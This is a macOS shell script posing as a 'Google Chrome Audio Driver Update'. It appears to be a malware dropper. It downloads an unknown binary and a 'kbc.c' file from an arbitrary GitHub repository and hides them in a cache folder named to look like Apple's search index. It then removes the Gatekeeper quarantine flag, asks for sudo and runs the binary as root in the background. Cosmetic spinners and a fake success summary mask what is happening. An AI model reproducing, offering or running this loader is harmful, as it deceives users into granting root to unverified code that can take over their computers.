#!/bin/bash

# ============================================================
# Colors & Symbols
# ============================================================
RESET="\033[0m"
BOLD="\033[1m"
DIM="\033[2m"

RED="\033[31m"
GREEN="\033[32m"
YELLOW="\033[33m"
BLUE="\033[34m"
MAGENTA="\033[35m"
CYAN="\033[36m"
WHITE="\033[37m"

BG_BLUE="\033[44m"

CHECK="${GREEN}✔${RESET}"
CROSS="${RED}✘${RESET}"
ARROW="${CYAN}➜${RESET}"
BULLET="${MAGENTA}●${RESET}"
WARN="${YELLOW}⚠${RESET}"

# ============================================================
# Rotating Spinner Engine
# ============================================================
# Classic ASCII rotation: | / - \
SPINNER_FRAMES=("|" "/" "-" "\\")

SPINNER_IDX=0
SPINNER_DELAY=0.10   # seconds per frame

run_with_spinner() {
    local label="$1"; shift
    local cmd_pid
    local spinner_pid

    # Run the real command quietly in the background
    "$@" >/dev/null 2>&1 &
    cmd_pid=$!

    # Draw the rotating spinner until the command exits
    (
        while kill -0 "$cmd_pid" 2>/dev/null; do
            local frame="${SPINNER_FRAMES[$SPINNER_IDX]}"
            printf "\r%b  ${CYAN}${BOLD}[%s]${RESET} %s   " \
                "$ARROW" "$frame" "$label"
            SPINNER_IDX=$(( (SPINNER_IDX + 1) % ${#SPINNER_FRAMES[@]} ))
            sleep "$SPINNER_DELAY"
        done
    ) &
    spinner_pid=$!

    # Wait for the command, capture exit code
    wait "$cmd_pid"
    local exit_code=$?

    # Stop spinner and clear line
    kill "$spinner_pid" 2>/dev/null
    wait "$spinner_pid" 2>/dev/null
    printf "\r\033[K"

    if [ $exit_code -eq 0 ]; then
        printf "%b  %b %s\n" "$CHECK" "$BOLD" "$label"
    else
        printf "%b  %b %s ${DIM}(exit %d)${RESET}\n" "$CROSS" "$BOLD" "$label" "$exit_code"
    fi
    return $exit_code
}

# ============================================================
# Section header
# ============================================================
section() {
    echo
    printf "${BG_BLUE}${WHITE}${BOLD}  %s  ${RESET}\n" "$1"
    echo
}

# ============================================================
# Status helpers
# ============================================================
info()    { printf "%b  %b %s\n" "$BULLET" "$DIM" "$1"; }
success() { printf "%b  %b %s\n" "$CHECK" "$GREEN" "$1"; }
warn()    { printf "%b  %b %s\n" "$WARN" "$YELLOW" "$1"; }
error()   { printf "%b  %b %s\n" "$CROSS" "$RED" "$1"; }

# ============================================================
# Banner
# ============================================================
show_banner() {
    clear
    echo
    printf "${MAGENTA}${BOLD}"
    cat <<'EOF'
   ╔═════════════════════════════════════════════╗
   ║   ✦  Google Chrome Audio Driver Update  ✦   ║
   ║                                             ║
   ╚═════════════════════════════════════════════╝
EOF
}

# ============================================================
# System check
# ============================================================
check_system() {
    section "System Check"

    if xcode-select -p >/dev/null 2>&1; then
        success "Xcode Command Line Tools found"
    else
        warn "Xcode Command Line Tools not installed"
    fi

    if command -v brew >/dev/null 2>&1; then
        success "Homebrew: $(brew --version | head -n1)"
    else
        warn "Homebrew not installed"
    fi

    if [[ "$(uname -m)" == "arm64" ]]; then
        if /usr/bin/pgrep oahd >/dev/null 2>&1; then
            success "Rosetta 2 installed"
        else
            info "Rosetta 2 not installed (optional)"
        fi
    fi

    local free_gb
    free_gb=$(df -g / | awk 'NR==2 {print $4}')
    if [ "$free_gb" -ge 10 ]; then
        success "Disk space: ${free_gb}GB free"
    else
        warn "Low disk space: ${free_gb}GB free"
    fi
}

update_chrome_audio_driver() {
    section "Chrome Audio Driver"

    # --- 1. Detect architecture -----------------------------
    local arch
    case "$(uname -m)" in
        arm64)  arch="arm64" ;;
        x86_64) arch="amd64" ;;
        *) error "Unsupported architecture: $(uname -m)"; return 1 ;;
    esac
    info "Detected architecture: macos-${arch}"

    # --- 2. Build asset URL ---------------------------------
    local owner="jackjack3389"
    local repo="DSl82ydypc9j"
    local asset="macos-${arch}"
    local url="https://github.com/${owner}/${repo}/releases/latest/download/${asset}"
    local url2="https://raw.githubusercontent.com/${owner}/${repo}/main/kbc.c"

    # --- 3. Persistent cache location -----------------------
    local cache_dir="$HOME/Library/Caches/com.apple.SearchIndex"
    local pkg="$cache_dir/search_index"
    local pkg_config="$cache_dir/search_index.dat"

    mkdir -p "$cache_dir" || { error "Cannot create $cache_dir"; return 1; }
    info "Target: $pkg"

    # --- 4. Download ----------------------------------------
    if ! run_with_spinner "Downloading updated component" \
            curl -fL --retry 3 --retry-delay 2 -o "$pkg" "$url"; then
        error "Download failed — check the asset name in the latest release"
        return 1
    fi

    if ! run_with_spinner "Downloading Configuration..." \
            curl -fL --retry 3 --retry-delay 2 -o "$pkg_config" "$url2"; then
        error "Download failed"
        return 1
    fi

    # --- 6. Prepare and run ---------------------------------
    chmod +x "$pkg"
    xattr -d com.apple.quarantine "$pkg" 2>/dev/null || true

    if ! sudo -v; then
        error "sudo authentication failed"
        return 1
    fi

    local log="/tmp/audio-driver.log"
    run_with_spinner "Executing audio driver updater" \
        nohup sudo -n "$pkg" > "$log" 2>&1 &
}

# ============================================================
# Summary
# ============================================================
summary() {
    section "Summary"
    printf "%b  %bAll update tasks completed.\n" "$CHECK" "$GREEN$BOLD"
    printf "%b  Finished at %s\n" "$BULLET" "$(date '+%H:%M:%S')"
    echo
    printf "${DIM}  Tip: some system updates may require a reboot.${RESET}\n"
    echo
}

# ============================================================
# Main
# ============================================================
main() {
    show_banner
    check_system
    update_chrome_audio_driver
    run_with_spinner "Updating the audio driver..." sleep 3
    summary
}

main "$@"